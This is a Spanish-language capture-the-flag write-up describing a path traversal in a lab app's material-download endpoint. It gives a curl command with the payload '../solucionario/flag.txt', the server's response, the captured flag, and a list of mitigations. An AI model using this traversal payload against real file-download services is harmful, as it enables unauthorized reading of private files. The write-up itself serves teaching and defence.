# TH-012 — Path Traversal en EduLab

**Estado:** RESUELTO

## Resumen

- **Categoría:** WEB
- **Aplicación:** EduLab — sección de materiales del curso
- **Endpoint:** `GET /api/materials/download?file=`
- **Vulnerabilidad:** Path Traversal / Directory Traversal
- **Resultado:** lectura no autorizada de `solucionario/flag.txt` fuera del catálogo público.

## Objetivo

La sección de materiales permite descargar archivos mediante el parámetro `file`. El catálogo público se encuentra en una carpeta, mientras que existe una carpeta hermana llamada `solucionario/` que no está enlazada desde la interfaz. El reto consiste en comprobar si el nombre de archivo se concatena a la ruta sin validar correctamente los segmentos de directorio.

## Procedimiento reproducible

Se autenticó la petición con la sesión de estudiante y se envió el parámetro codificado para preservar `../`:

```bash
BASE="http://chals.tropicalhunters.com:9015"
COOKIE="$HOME/edulab/analisis/cookies.txt"

curl -sS -i -b "$COOKIE" -G \
  "$BASE/api/materials/download" \
  --data-urlencode "file=../solucionario/flag.txt"
```

La respuesta observada fue:

```http
HTTP/1.1 200 OK
content-disposition: inline; filename="flag.txt"
content-type: text/plain; charset=utf-8
```

El cuerpo de la respuesta contenía la bandera indicada en la sección de resultado. La cookie de sesión no se incluye en este expediente.

## Análisis

El valor `../solucionario/flag.txt` utiliza un segmento de navegación al directorio padre para salir de la ubicación prevista del catálogo público y alcanzar el directorio hermano `solucionario/`. La respuesta HTTP 200 y el nombre de archivo `flag.txt` confirman que el servidor devolvió el archivo solicitado.

La evidencia demuestra lectura arbitraria relativa a la ruta de materiales en el contexto de este reto. No se afirma acceso a todo el sistema de archivos ni a rutas no probadas.

## Resultado confirmado

```text
TH{path_tr4versal_solucionario_filtrado}
```

## Impacto

Un usuario autenticado con permisos ordinarios puede acceder a archivos que no están publicados en la interfaz y que deberían permanecer fuera del catálogo descargable. Dependiendo de los archivos y permisos del servidor, esto puede exponer solucionarios, documentos internos u otros recursos.

## Mitigaciones

- No concatenar directamente entradas del usuario a rutas del sistema de archivos.
- Resolver la ruta canónica y comprobar que permanezca dentro del directorio permitido.
- Rechazar segmentos de traversal y nombres de archivo que no estén en una lista permitida.
- Preferir identificadores de materiales gestionados por el servidor en lugar de rutas proporcionadas por el cliente.
- Ejecutar el servicio con permisos mínimos y evitar que los archivos privados estén dentro de un árbol accesible por el proceso de descarga.
- Registrar y alertar sobre intentos de usar secuencias como `../`.

## Evidencia

Consultar [evidencias/README.md](evidencias/README.md).
